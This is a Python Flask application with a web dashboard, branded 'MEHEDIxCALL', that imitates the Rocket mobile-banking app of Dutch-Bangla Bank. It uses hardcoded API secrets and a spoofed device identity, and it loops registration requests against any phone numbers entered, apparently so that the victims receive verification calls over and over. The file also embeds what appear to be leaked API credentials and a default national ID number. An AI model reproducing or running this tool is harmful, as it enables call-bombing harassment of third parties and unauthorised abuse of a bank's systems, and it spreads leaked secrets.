#!/usr/bin/env python3
"""MEHEDIxCALL — Flask backend + web UI"""

import sys, json, time, random, base64, os, hashlib, re, threading
from datetime import datetime
from collections import defaultdict

from flask import (Flask, request, jsonify, render_template_string,
                   redirect, url_for, make_response)
import requests as http_req
from Crypto.Cipher import AES

# ──────────────────────────────────────────────
#  Config (from x.py)
# ──────────────────────────────────────────────
API_PASSWORD   = "sdfheu$*sdfGw2"
BASIC_AUTH     = "cm9ja2V0LWFwcC1lbmM6UmsjdDQwY2tFdCoj"
BASE_URL       = "https://rocket-consumertxnservice.dutchbanglabank.com/apigw/v1"
DEVICE_ID      = "ANDROID-01968184976"
DEVICE_INFO    = "SP1A.210812.016-itel S665L"
CLIENT_VERSION = "3.1.6"
DEFAULT_NID    = "5845888855"
WEB_SECRET_KEY = "MEHEDI"

app = Flask(__name__)

# ──────────────────────────────────────────────
#  Crypto helpers
# ──────────────────────────────────────────────
def get_key(salt: bytes) -> bytes:
    return hashlib.pbkdf2_hmac("sha256", API_PASSWORD.encode(), salt, 65536, dklen=32)

def encrypt_payload(payload: dict) -> str:
    raw   = json.dumps(payload, ensure_ascii=False).encode()
    iv    = os.urandom(16)
    salt  = os.urandom(16)
    key   = get_key(salt)
    cipher = AES.new(key, AES.MODE_GCM, nonce=iv, mac_len=16)
    ct, tag = cipher.encrypt_and_digest(raw)
    return base64.b64encode(iv + salt + ct + tag).decode()

def decrypt_payload(b64: str) -> dict:
    raw   = base64.b64decode(b64)
    iv    = raw[:16];  salt = raw[16:32]; ct = raw[32:-16]; tag = raw[-16:]
    key   = get_key(salt)
    cipher = AES.new(key, AES.MODE_GCM, nonce=iv, mac_len=16)
    return json.loads(cipher.decrypt_and_verify(ct, tag))

def make_ref_id(prefix: str = "login") -> str:
    now = time.time()
    dt  = datetime.fromtimestamp(now).strftime("%Y%m%d%H%M%S")
    ms  = str(int((now % 1) * 1000)).zfill(3)
    time.sleep(random.randint(1, 50) / 1000)
    return f"{prefix}--{dt}{ms}"

def api_call(endpoint: str, payload: dict, token: str = None) -> dict:
    headers = {
        "Authorization":   f"Basic {BASIC_AUTH}",
        "CHANNEL_ID":      "ROCKET_APP_USER",
        "Content-Type":    "application/json; charset=utf-8",
        "Host":            "rocket-consumertxnservice.dutchbanglabank.com",
        "Connection":      "Keep-Alive",
        "Accept-Encoding": "gzip",
        "User-Agent":      "okhttp/4.9.3",
    }
    if token:
        headers["Authorization"] = f"Bearer {token}"
    body = json.dumps({"userData": encrypt_payload(payload)})
    resp = http_req.post(f"{BASE_URL}/{endpoint}", data=body, headers=headers, timeout=30)
    resp.raise_for_status()
    result = resp.json()
    if result.get("userData"):
        return decrypt_payload(result["userData"])
    return result

# ──────────────────────────────────────────────
#  Core runner (single attempt)
# ──────────────────────────────────────────────
def run_once(phone: str, nid: str = DEFAULT_NID) -> dict:
    result = {"phone": phone, "nid": nid, "steps": [], "success": False}
    if not re.fullmatch(r"01[0-9]{9}", phone):
        result["error"] = "Invalid phone number"
        return result
    try:
        login_resp = api_call("login", {
            "apiId": 102, "deviceId": DEVICE_ID, "deviceInfo": DEVICE_INFO,
            "clientVersion": CLIENT_VERSION, "refId": make_ref_id("login"),
            "sessionId": "123", "clientLanguage": "EN",
            "data": {"appType": "C", "rocketSessionId": "1234",
                     "userId": phone, "version": CLIENT_VERSION},
        })
        if login_resp.get("status") != "SUCCESS":
            result["steps"].append({"step": "login", "status": "FAILED",
                                    "message": login_resp.get("message", "")})
            return result
        token      = login_resp["data"]["accessToken"]
        session_id = login_resp["data"]["sessionId"]
        result["steps"].append({"step": "login", "status": "SUCCESS"})

        user_resp  = api_call("userService", {
            "apiId": 3042, "deviceId": DEVICE_ID, "deviceInfo": DEVICE_INFO,
            "clientVersion": CLIENT_VERSION, "refId": make_ref_id("reg-init"),
            "sessionId": session_id, "clientLanguage": "EN",
            "data": {"appType": "C", "initiatorId": phone,
                     "rocketSessionId": "7654321", "userId": "",
                     "version": CLIENT_VERSION, "deviceType": "ANDROID"},
        }, token)
        user_type  = (user_resp.get("data") or {}).get("userType", "?")
        promt_user = (user_resp.get("data") or {}).get("promtUser", "")
        result["steps"].append({
            "step": "userService", "status": user_resp.get("status", ""),
            "userType": user_type, "promtUser": promt_user,
            "message": user_resp.get("message", ""),
        })
        if user_resp.get("status") != "SUCCESS":
            result["error"] = user_resp.get("message", "userService failed")
            return result

        if user_type == "NEW":
            nid_resp = api_call("userService", {
                "apiId": 3002, "deviceId": DEVICE_ID, "deviceInfo": DEVICE_INFO,
                "clientVersion": CLIENT_VERSION, "refId": make_ref_id("nid-check"),
                "sessionId": session_id, "clientLanguage": "EN",
                "data": {"nidNo": nid, "initiatorId": phone},
            }, token)
            result["steps"].append({"step": "nid_check",
                                    "status": nid_resp.get("status", ""),
                                    "message": nid_resp.get("message", "")})
            try:
                final_resp = api_call("userService", {
                    "apiId": 3034, "deviceId": DEVICE_ID, "deviceInfo": DEVICE_INFO,
                    "clientVersion": CLIENT_VERSION, "refId": make_ref_id("reg-init"),
                    "sessionId": "123", "clientLanguage": "EN",
                    "data": {"appType": "C", "initiatorId": phone,
                             "rocketSessionId": "7654321", "userId": "",
                             "version": CLIENT_VERSION, "deviceType": "ANDROID"},
                }, token)
                result["steps"].append({"step": "final_trigger",
                                        "status": final_resp.get("status", ""),
                                        "message": final_resp.get("message", "")})
            except Exception as e:
                result["steps"].append({"step": "final_trigger",
                                        "status": "ERROR", "message": str(e)})
            if promt_user == "Y":
                result["success"] = True
                result["callWillCome"] = True
        elif user_type == "OLD":
            result["success"]           = True
            result["alreadyRegistered"] = True
    except Exception as e:
        result["error"] = str(e)
    return result

# ──────────────────────────────────────────────
#  Instance tracker
#  instances[phone] = {
#    "phone", "nid", "status": running|paused|stopped|success|failed,
#    "attempts", "successes", "last_result", "log": [...], "paused": bool, "stop": bool
#  }
# ──────────────────────────────────────────────
instances: dict = {}
instances_lock  = threading.Lock()

def worker(phone: str, nid: str):
    while True:
        with instances_lock:
            inst = instances.get(phone)
            if inst is None or inst["stop"]:
                if inst: inst["status"] = "stopped"
                break
            if inst["paused"]:
                inst["status"] = "paused"
                # wait without holding lock
            paused = inst["paused"]

        if paused:
            time.sleep(0.5)
            continue

        with instances_lock:
            inst = instances[phone]
            inst["status"] = "running"
            inst["attempts"] += 1

        result = run_once(phone, nid)

        with instances_lock:
            inst = instances[phone]
            inst["last_result"] = result
            ts = datetime.now().strftime("%H:%M:%S")
            if result.get("success"):
                inst["successes"] += 1
                inst["log"].append({"ts": ts, "ok": True,
                                    "msg": "SUCCESS — call incoming" if result.get("callWillCome") else "SUCCESS — already registered"})
                inst["status"] = "retrying"
            else:
                err = result.get("error") or (result["steps"][-1]["message"] if result["steps"] else "unknown")
                inst["log"].append({"ts": ts, "ok": False, "msg": f"FAIL — {err}"})
                inst["status"] = "retrying"

        time.sleep(random.uniform(1.5, 3.5))   # backoff between retries


def start_instance(phone: str, nid: str):
    with instances_lock:
        if phone in instances:
            inst = instances[phone]
            # resume if paused/stopped
            inst["paused"] = False
            inst["stop"]   = False
            inst["status"] = "running"
            if not inst.get("thread") or not inst["thread"].is_alive():
                t = threading.Thread(target=worker, args=(phone, nid), daemon=True)
                inst["thread"] = t
                t.start()
            return
        inst = {
            "phone": phone, "nid": nid, "status": "running",
            "attempts": 0, "successes": 0, "last_result": None,
            "log": [], "paused": False, "stop": False,
        }
        instances[phone] = inst
    t = threading.Thread(target=worker, args=(phone, nid), daemon=True)
    with instances_lock:
        instances[phone]["thread"] = t
    t.start()

# ──────────────────────────────────────────────
#  Auth helpers
# ──────────────────────────────────────────────
def authed(req):
    return req.cookies.get("mcx_key") == WEB_SECRET_KEY

# ──────────────────────────────────────────────
#  Routes
# ──────────────────────────────────────────────
@app.route("/", methods=["GET"])
def index():
    if not authed(request):
        return redirect(url_for("login_page"))
    return render_template_string(HTML_APP)

@app.route("/login", methods=["GET", "POST"])
def login_page():
    err = ""
    if request.method == "POST":
        key = request.form.get("key", "").strip()
        if key == WEB_SECRET_KEY:
            resp = make_response(redirect(url_for("index")))
            resp.set_cookie("mcx_key", key, max_age=86400 * 7, httponly=True, samesite="Lax")
            return resp
        err = "Wrong key."
    return render_template_string(HTML_LOGIN, err=err)

@app.route("/logout")
def logout():
    resp = make_response(redirect(url_for("login_page")))
    resp.delete_cookie("mcx_key")
    return resp

@app.route("/api/start", methods=["POST"])
def api_start():
    if not authed(request): return jsonify({"error": "unauth"}), 401
    data   = request.get_json(force=True)
    phones = data.get("phones", [])
    nid    = data.get("nid", DEFAULT_NID).strip() or DEFAULT_NID
    added  = []
    for ph in phones:
        ph = ph.strip()
        if ph:
            start_instance(ph, nid)
            added.append(ph)
    return jsonify({"started": added})

@app.route("/api/pause", methods=["POST"])
def api_pause():
    if not authed(request): return jsonify({"error": "unauth"}), 401
    phone = request.get_json(force=True).get("phone")
    with instances_lock:
        if phone in instances:
            instances[phone]["paused"] = True
            instances[phone]["status"] = "paused"
    return jsonify({"ok": True})

@app.route("/api/resume", methods=["POST"])
def api_resume():
    if not authed(request): return jsonify({"error": "unauth"}), 401
    phone = request.get_json(force=True).get("phone")
    with instances_lock:
        if phone in instances:
            inst = instances[phone]
            inst["paused"] = False
            inst["stop"]   = False
            if not inst["thread"].is_alive():
                t = threading.Thread(target=worker, args=(phone, inst["nid"]), daemon=True)
                inst["thread"] = t
                t.start()
            inst["status"] = "running"
    return jsonify({"ok": True})

@app.route("/api/stop", methods=["POST"])
def api_stop():
    if not authed(request): return jsonify({"error": "unauth"}), 401
    phone = request.get_json(force=True).get("phone")
    with instances_lock:
        if phone in instances:
            instances[phone]["stop"]   = True
            instances[phone]["status"] = "stopped"
    return jsonify({"ok": True})

@app.route("/api/remove", methods=["POST"])
def api_remove():
    if not authed(request): return jsonify({"error": "unauth"}), 401
    phone = request.get_json(force=True).get("phone")
    with instances_lock:
        if phone in instances:
            instances[phone]["stop"] = True
            del instances[phone]
    return jsonify({"ok": True})

@app.route("/api/stop_all", methods=["POST"])
def api_stop_all():
    if not authed(request): return jsonify({"error": "unauth"}), 401
    with instances_lock:
        for inst in instances.values():
            inst["stop"]   = True
            inst["status"] = "stopped"
    return jsonify({"ok": True})

@app.route("/api/status", methods=["GET"])
def api_status():
    if not authed(request): return jsonify({"error": "unauth"}), 401
    with instances_lock:
        out = {}
        for ph, inst in instances.items():
            out[ph] = {
                "phone":    inst["phone"],
                "nid":      inst["nid"],
                "status":   inst["status"],
                "attempts": inst["attempts"],
                "successes":inst["successes"],
                "log":      inst["log"][-20:],  # last 20 entries
            }
    return jsonify(out)

# ──────────────────────────────────────────────
#  HTML — Login page
# ──────────────────────────────────────────────
HTML_LOGIN = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>MEHEDIxCALL — Login</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@400;600&display=swap" rel="stylesheet">
<style>
*{box-sizing:border-box;margin:0;padding:0}
:root{
  --bg:#080810;--surface:#0f0f1a;--surface2:#13131f;
  --border:#1c1c2e;--border2:#222235;
  --accent:#4f8eff;--success:#00e676;--err:#ff4757;
  --text:#dde1f0;--muted:#4a4a6a;--dim:#282840
}
body{background:var(--bg);color:var(--text);
     font-family:'Inter',system-ui,sans-serif;
     min-height:100vh;display:flex;align-items:center;justify-content:center;
     background-image:radial-gradient(ellipse 60% 50% at 50% 0%,#4f8eff0d 0%,transparent 70%)}
.wrap{width:100%;max-width:360px;padding:16px}
.box{background:var(--surface);border:1px solid var(--border);
     border-radius:16px;padding:36px 32px;
     box-shadow:0 24px 64px #00000055,0 0 0 1px #ffffff05 inset}
.logo{text-align:center;margin-bottom:32px}
.logo-mark{font-family:'JetBrains Mono',monospace;font-size:1.35rem;font-weight:600;
            color:var(--text);letter-spacing:-.5px;line-height:1}
.logo-mark span{color:var(--accent)}
.logo-sub{color:var(--muted);font-size:.78rem;margin-top:8px;letter-spacing:.3px}
.field{margin-bottom:16px}
.field label{display:block;font-size:.75rem;font-weight:600;color:var(--muted);
             margin-bottom:8px;letter-spacing:.5px}
.field input{width:100%;background:var(--surface2);border:1px solid var(--border2);
             border-radius:9px;color:var(--text);padding:11px 14px;
             font-size:.92rem;font-family:'Inter',sans-serif;
             outline:none;transition:border-color .15s,box-shadow .15s}
.field input:focus{border-color:var(--accent);box-shadow:0 0 0 3px #4f8eff18}
.field input::placeholder{color:var(--muted)}
.btn{width:100%;margin-top:8px;padding:12px;
     background:var(--accent);border:none;border-radius:9px;
     color:#fff;font-size:.88rem;font-weight:700;font-family:'Inter',sans-serif;
     cursor:pointer;letter-spacing:.3px;transition:background .15s,transform .1s;
     box-shadow:0 4px 20px #4f8eff30}
.btn:hover{background:#6b9fff;transform:translateY(-1px)}
.btn:active{transform:translateY(0)}
.err{margin-top:14px;padding:10px 14px;background:#ff475714;
     border:1px solid #ff475730;border-radius:8px;
     color:var(--err);font-size:.82rem;text-align:center}
.divider{height:1px;background:var(--border);margin:24px 0}
.lock-icon{font-size:2rem;margin-bottom:12px;display:block}
</style>
</head>
<body>
<div class="wrap">
  <div class="box">
    <div class="logo">
      <span class="lock-icon">⬡</span>
      <div class="logo-mark">MEHEDI<span>x</span>CALL</div>
      <div class="logo-sub">Restricted access — key required</div>
    </div>
    <form method="POST">
      <div class="field">
        <label>Access Key</label>
        <input type="password" name="key" placeholder="••••••••••••" autofocus autocomplete="off">
      </div>
      <button class="btn" type="submit">Authenticate</button>
      {% if err %}<div class="err">{{ err }}</div>{% endif %}
    </form>
  </div>
</div>
</body>
</html>"""

# ──────────────────────────────────────────────
#  HTML — Main App
# ──────────────────────────────────────────────
HTML_APP = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>MEHEDIxCALL</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
:root{
  --bg:#0a0a0f;--surface:#12121a;--surface2:#16161f;
  --border:#1e1e2e;--border2:#262636;
  --accent:#6c63ff;--accent2:#ff6584;--accent3:#22d3ee;
  --text:#e0e0f0;--muted:#6b6b8a;--dim:#3a3a55;
  --success:#22c55e;--warn:#f59e0b;--err:#ef4444;--info:#38bdf8
}
body{background:var(--bg);color:var(--text);
     font-family:'Segoe UI',system-ui,sans-serif;min-height:100vh}

/* ── top bar ── */
.topbar{display:flex;align-items:center;justify-content:space-between;
        padding:14px 24px;background:var(--surface);
        border-bottom:1px solid var(--border);position:sticky;top:0;z-index:100}
.brand{font-size:1.1rem;font-weight:800;letter-spacing:1.5px;
       background:linear-gradient(135deg,var(--accent),var(--accent2));
       -webkit-background-clip:text;-webkit-text-fill-color:transparent}
.topbar-right{display:flex;gap:10px;align-items:center}
.pill{background:var(--surface2);border:1px solid var(--border2);border-radius:20px;
      padding:5px 14px;font-size:.78rem;color:var(--muted);cursor:pointer;transition:.15s}
.pill:hover{border-color:var(--accent);color:var(--accent)}
.pill.danger:hover{border-color:var(--err);color:var(--err)}
#live-dot{width:8px;height:8px;border-radius:50%;background:var(--success);
          display:inline-block;margin-right:6px;
          box-shadow:0 0 6px var(--success);animation:pulse 1.4s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.4}}

/* ── layout ── */
.main{max-width:900px;margin:0 auto;padding:24px 16px}

/* ── input panel ── */
.panel{background:var(--surface);border:1px solid var(--border);
       border-radius:14px;padding:22px;margin-bottom:22px}
.panel-title{font-size:.72rem;letter-spacing:1.5px;color:var(--muted);
             text-transform:uppercase;margin-bottom:14px}
.input-row{display:flex;gap:10px;flex-wrap:wrap}
textarea{flex:1;min-width:200px;min-height:80px;background:#0d0d14;
         border:1px solid var(--border);border-radius:8px;
         color:var(--text);padding:10px 12px;font-size:.9rem;
         resize:vertical;outline:none;font-family:monospace;transition:.2s}
textarea:focus{border-color:var(--accent);box-shadow:0 0 0 3px #6c63ff22}
.side-inputs{display:flex;flex-direction:column;gap:8px;min-width:160px}
input[type=text]{background:#0d0d14;border:1px solid var(--border);
                 border-radius:8px;color:var(--text);padding:9px 12px;
                 font-size:.88rem;outline:none;width:100%;transition:.2s}
input[type=text]:focus{border-color:var(--accent);box-shadow:0 0 0 3px #6c63ff22}
.btn-row{display:flex;gap:8px;margin-top:12px;flex-wrap:wrap}
.btn{padding:10px 20px;border:none;border-radius:8px;font-weight:700;
     font-size:.85rem;cursor:pointer;letter-spacing:.5px;transition:.15s}
.btn-primary{background:var(--accent);color:#fff}
.btn-primary:hover{background:#7c72ff;transform:translateY(-1px)}
.btn-danger{background:transparent;border:1px solid var(--err);color:var(--err)}
.btn-danger:hover{background:var(--err);color:#fff}
.btn-sm{padding:5px 12px;font-size:.76rem;border-radius:6px}

/* ── stats bar ── */
.stats{display:flex;gap:16px;margin-bottom:18px;flex-wrap:wrap}
.stat{background:var(--surface);border:1px solid var(--border);
      border-radius:10px;padding:12px 18px;flex:1;min-width:110px;text-align:center}
.stat-val{font-size:1.4rem;font-weight:800}
.stat-lbl{font-size:.72rem;color:var(--muted);margin-top:2px;letter-spacing:.5px;text-transform:uppercase}
.c-accent{color:var(--accent)} .c-success{color:var(--success)}
.c-err{color:var(--err)} .c-warn{color:var(--warn)}

/* ── cards grid ── */
#cards{display:grid;gap:14px;grid-template-columns:repeat(auto-fill,minmax(260px,1fr))}

.card{background:var(--surface);border:1px solid var(--border);
      border-radius:12px;padding:16px;position:relative;transition:.2s}
.card.status-running{border-color:#6c63ff44}
.card.status-success{border-color:#22c55e55;background:#0d1a0d}
.card.status-failed,.card.status-stopped{border-color:#3a3a55}
.card.status-paused{border-color:#f59e0b44}
.card.status-retrying{border-color:#38bdf844}

.card-header{display:flex;align-items:center;justify-content:space-between;margin-bottom:10px}
.card-phone{font-size:1rem;font-weight:700;font-family:monospace;letter-spacing:1px}
.badge{font-size:.7rem;font-weight:700;padding:3px 9px;border-radius:20px;letter-spacing:.5px;text-transform:uppercase}
.badge-running{background:#6c63ff22;color:var(--accent)}
.badge-success{background:#22c55e22;color:var(--success)}
.badge-failed,.badge-stopped{background:#3a3a5522;color:var(--muted)}
.badge-paused{background:#f59e0b22;color:var(--warn)}
.badge-retrying{background:#38bdf822;color:var(--info)}

.card-stats{display:flex;gap:12px;margin-bottom:10px;font-size:.8rem}
.cs{color:var(--muted)}.cs span{color:var(--text);font-weight:600}

.log-scroll{max-height:90px;overflow-y:auto;background:#0d0d14;
            border-radius:6px;padding:6px 8px;font-size:.72rem;
            font-family:monospace;border:1px solid var(--border2)}
.log-scroll::-webkit-scrollbar{width:4px}
.log-scroll::-webkit-scrollbar-thumb{background:var(--dim);border-radius:2px}
.log-line{padding:2px 0;border-bottom:1px solid #1a1a2a}
.log-line:last-child{border-bottom:none}
.log-ok{color:var(--success)} .log-fail{color:var(--err)}
.log-ts{color:var(--dim);margin-right:5px}

.card-actions{display:flex;gap:6px;margin-top:10px;flex-wrap:wrap}

/* ── spinner ── */
.spin{display:inline-block;width:10px;height:10px;border:2px solid var(--border2);
      border-top-color:var(--accent);border-radius:50%;animation:spin .7s linear infinite;
      margin-right:4px;vertical-align:middle}
@keyframes spin{to{transform:rotate(360deg)}}

/* ── empty state ── */
.empty{text-align:center;padding:60px 20px;color:var(--muted)}
.empty-icon{font-size:2.5rem;margin-bottom:12px}
.empty-text{font-size:.9rem}

/* ── toast ── */
#toast{position:fixed;bottom:24px;right:24px;background:var(--surface);
       border:1px solid var(--border);border-radius:10px;padding:12px 18px;
       font-size:.85rem;box-shadow:0 4px 20px #0009;
       transform:translateY(80px);opacity:0;transition:.3s;z-index:999}
#toast.show{transform:translateY(0);opacity:1}
</style>
</head>
<body>

<div class="topbar">
  <div class="brand">MEHEDIxCALL</div>
  <div class="topbar-right">
    <span><span id="live-dot"></span><span style="font-size:.8rem;color:var(--muted)">LIVE</span></span>
    <span class="pill danger" onclick="stopAll()">Stop All</span>
    <a href="/logout" class="pill" style="text-decoration:none">Logout</a>
  </div>
</div>

<div class="main">

  <!-- input panel -->
  <div class="panel">
    <div class="panel-title">Add Numbers</div>
    <div class="input-row">
      <textarea id="phones" placeholder="One phone number per line&#10;01XXXXXXXXX&#10;01XXXXXXXXX&#10;..."></textarea>
      <div class="side-inputs">
        <label style="font-size:.75rem;color:var(--muted)">NID (optional)</label>
        <input type="text" id="nid" placeholder="Default NID" value="">
      </div>
    </div>
    <div class="btn-row">
      <button class="btn btn-primary" onclick="startNumbers()">▶ Start</button>
      <button class="btn btn-danger btn-sm" onclick="stopAll()">■ Stop All</button>
    </div>
  </div>

  <!-- stats -->
  <div class="stats">
    <div class="stat"><div class="stat-val c-accent" id="s-total">0</div><div class="stat-lbl">Total</div></div>
    <div class="stat"><div class="stat-val c-success" id="s-running">0</div><div class="stat-lbl">Running</div></div>
    <div class="stat"><div class="stat-val c-warn" id="s-paused">0</div><div class="stat-lbl">Paused</div></div>
    <div class="stat"><div class="stat-val c-success" id="s-success">0</div><div class="stat-lbl">Success</div></div>
    <div class="stat"><div class="stat-val c-err" id="s-stopped">0</div><div class="stat-lbl">Stopped</div></div>
  </div>

  <!-- cards -->
  <div id="cards"><div class="empty"><div class="empty-icon">📡</div>
    <div class="empty-text">No instances yet. Add phone numbers above.</div></div></div>

</div>

<div id="toast"></div>

<script>
const STATUS_LABEL = {
  running:'RUNNING', retrying:'RETRYING', paused:'PAUSED',
  success:'SUCCESS', failed:'FAILED', stopped:'STOPPED'
};
const STATUS_BADGE = {
  running:'badge-running', retrying:'badge-retrying', paused:'badge-paused',
  success:'badge-success', failed:'badge-failed', stopped:'badge-stopped'
};

let lastState = {};

function toast(msg, ok=true){
  const el=document.getElementById('toast');
  el.textContent=msg;
  el.style.borderColor=ok?'var(--success)':'var(--err)';
  el.classList.add('show');
  setTimeout(()=>el.classList.remove('show'),2600);
}

async function post(url,body){
  const r=await fetch(url,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)});
  return r.json();
}

async function startNumbers(){
  const raw=document.getElementById('phones').value;
  const nid=document.getElementById('nid').value.trim();
  const phones=raw.split('\\n').map(s=>s.trim()).filter(Boolean);
  if(!phones.length){toast('Enter at least one number.',false);return;}
  const res=await post('/api/start',{phones,nid});
  if(res.started) toast(`Started ${res.started.length} number(s).`);
  document.getElementById('phones').value='';
}

async function pauseNum(ph){  await post('/api/pause',{phone:ph}); }
async function resumeNum(ph){ await post('/api/resume',{phone:ph}); }
async function stopNum(ph){   await post('/api/stop',{phone:ph}); }
async function removeNum(ph){ await post('/api/remove',{phone:ph}); renderCards(lastState); }
async function stopAll(){     await post('/api/stop_all',{}); toast('All stopped.'); }

function escHtml(s){ return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;'); }

function cardHtml(phone, inst){
  const st=inst.status||'';
  const badge=STATUS_BADGE[st]||'badge-stopped';
  const spin=(st==='running'||st==='retrying')?'<span class="spin"></span>':'';
  const logs=(inst.log||[]).slice().reverse().map(l=>{
    const cls=l.ok?'log-ok':'log-fail';
    return `<div class="log-line ${cls}"><span class="log-ts">${escHtml(l.ts)}</span>${escHtml(l.msg)}</div>`;
  }).join('');

  const actPause  = (st==='running'||st==='retrying') ? `<button class="btn btn-sm" style="background:#f59e0b22;color:var(--warn);border:1px solid #f59e0b44" onclick="pauseNum('${phone}')">⏸ Pause</button>` : '';
  const actResume = (st==='paused'||st==='stopped')    ? `<button class="btn btn-sm btn-primary" onclick="resumeNum('${phone}')">▶ Resume</button>` : '';
  const actStop   = (st!=='stopped'&&st!=='success')   ? `<button class="btn btn-sm btn-danger" onclick="stopNum('${phone}')">■ Stop</button>` : '';
  const actRemove = `<button class="btn btn-sm" style="background:transparent;border:1px solid var(--dim);color:var(--muted)" onclick="removeNum('${phone}')">✕ Remove</button>`;

  return `<div class="card status-${st}" id="card-${phone.replace(/\\D/g,'')}">
  <div class="card-header">
    <div class="card-phone">${escHtml(phone)}</div>
    <div class="badge ${badge}">${spin}${STATUS_LABEL[st]||st.toUpperCase()}</div>
  </div>
  <div class="card-stats">
    <span class="cs">Attempts: <span>${inst.attempts||0}</span></span>
    <span class="cs">Success: <span style="color:var(--success)">${inst.successes||0}</span></span>
  </div>
  <div class="log-scroll">${logs||'<span style="color:var(--dim)">Waiting for activity...</span>'}</div>
  <div class="card-actions">${actPause}${actResume}${actStop}${actRemove}</div>
</div>`;
}

function renderCards(state){
  lastState=state;
  const wrap=document.getElementById('cards');
  const phones=Object.keys(state);
  if(!phones.length){
    wrap.innerHTML='<div class="empty"><div class="empty-icon">📡</div><div class="empty-text">No instances yet. Add phone numbers above.</div></div>';
    return;
  }
  // update or insert cards
  phones.forEach(ph=>{
    const id='card-'+ph.replace(/\\D/g,'');
    const existing=document.getElementById(id);
    const html=cardHtml(ph,state[ph]);
    if(existing){ existing.outerHTML=html; }
    else{ wrap.insertAdjacentHTML('beforeend',html); }
  });
  // remove orphan cards
  wrap.querySelectorAll('.card').forEach(el=>{
    const ph=el.id.replace('card-','').replace(/^0*/,'');
    // find matching phone
    const found=phones.find(p=>p.replace(/\\D/g,'')==='0'+ph||p.replace(/\\D/g,'')==ph);
    if(!found) el.remove();
  });
  // update stats
  let running=0,paused=0,success=0,stopped=0;
  phones.forEach(ph=>{
    const s=state[ph].status;
    if(s==='running'||s==='retrying') running++;
    else if(s==='paused') paused++;
    else if(s==='success') success++;
    else if(s==='stopped'||s==='failed') stopped++;
  });
  document.getElementById('s-total').textContent=phones.length;
  document.getElementById('s-running').textContent=running;
  document.getElementById('s-paused').textContent=paused;
  document.getElementById('s-success').textContent=success;
  document.getElementById('s-stopped').textContent=stopped;
}

// poll every 1.5s
async function poll(){
  try{
    const r=await fetch('/api/status');
    const data=await r.json();
    renderCards(data);
  }catch(e){}
  setTimeout(poll,1500);
}

poll();
</script>
</body>
</html>"""

# ──────────────────────────────────────────────
if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 5000
    print(f"[MEHEDIxCALL] http://127.0.0.1:{port}")
    app.run(host="0.0.0.0", port=port, debug=False, threaded=True)
